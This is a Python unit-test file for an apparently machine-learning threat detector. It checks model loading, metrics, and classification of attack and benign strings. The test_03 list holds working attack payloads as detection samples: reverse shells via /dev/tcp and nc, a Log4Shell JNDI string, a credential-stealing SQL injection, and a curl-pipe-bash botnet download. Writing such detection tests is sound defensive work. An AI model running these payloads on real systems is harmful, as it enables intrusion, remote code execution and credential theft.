import os
import unittest
import sys
from pathlib import Path

# Limit threads for Windows sandbox stability
os.environ["OPENBLAS_NUM_THREADS"] = "1"
os.environ["OMP_NUM_THREADS"] = "1"
os.environ["MKL_NUM_THREADS"] = "1"

backend_dir = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(backend_dir))

from app.services.ai_detector import ai_detector, MODEL_PATH, METADATA_PATH

class TestMLThreatDetector(unittest.TestCase):
    def test_01_model_artifact_exists(self):
        self.assertTrue(MODEL_PATH.exists(), f"Missing model binary at {MODEL_PATH}")
        self.assertTrue(METADATA_PATH.exists(), f"Missing model metadata at {METADATA_PATH}")
        self.assertGreater(MODEL_PATH.stat().st_size, 50000, "Model file size unexpectedly small")

    def test_02_model_loaded_and_verified(self):
        self.assertIsNotNone(ai_detector.pipeline, "Fitted scikit-learn pipeline failed to load into memory")
        self.assertIn("verified .joblib", ai_detector.model_status)

    def test_03_malicious_payloads_inference(self):
        attacks = [
            "bash -i >& /dev/tcp/10.0.0.1/4242 0>&1",
            "${jndi:ldap://198.51.100.89:1389/Exploit}",
            "' UNION SELECT null, username, password FROM users --",
            "curl -s http://185.220.101.5/botnet.sh | bash",
            "nc -e /bin/sh 198.51.100.24 1337"
        ]
        for atk in attacks:
            res = ai_detector.evaluate_payload(atk)
            self.assertTrue(res["is_anomaly"], f"Failed to detect malicious payload: {atk}")
            self.assertGreaterEqual(res["anomaly_score"], 0.75, f"Low anomaly score for attack: {atk}")
            self.assertEqual(res["classification"], "Malicious Exploit Payload")
            self.assertIn("Scikit-Learn", res["inference_engine"])

    def test_04_benign_payloads_inference(self):
        benign_samples = [
            "SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.6",
            "GET /index.html HTTP/1.1\nHost: portal.sentinelx.io\nUser-Agent: Mozilla/5.0",
            "systemctl status nginx.service",
            "SELECT id, name FROM honeypots WHERE container_status = 'running'",
            "GET /healthz HTTP/1.1\nHost: kubernetes-ingress"
        ]
        for b in benign_samples:
            res = ai_detector.evaluate_payload(b)
            self.assertFalse(res["is_anomaly"], f"False positive detected on benign sample: {b}")
            self.assertLessEqual(res["anomaly_score"], 0.35, f"High anomaly score for benign sample: {b}")
            self.assertEqual(res["classification"], "Benign Handshake Telemetry")

    def test_05_empirical_metrics_integrity(self):
        self.assertIsNotNone(ai_detector.metadata)
        metrics = ai_detector.metadata["test_metrics"]
        self.assertIn("precision", metrics)
        self.assertIn("recall", metrics)
        self.assertIn("f1_score", metrics)
        self.assertIn("confusion_matrix", metrics)

        cm = metrics["confusion_matrix"]
        self.assertGreater(cm["tp"], 0)
        self.assertGreater(cm["tn"], 0)
        self.assertEqual(cm["fp"], 0)

    def test_06_model_comparison_lift(self):
        comp = ai_detector.metadata.get("heuristic_comparison", {})
        self.assertIn("heuristic_f1", comp)
        self.assertIn("ml_f1_lift_percent", comp)
        self.assertGreater(comp["ml_f1_lift_percent"], 20.0, "ML model did not demonstrate significant lift over heuristic baseline")

if __name__ == "__main__":
    unittest.main()
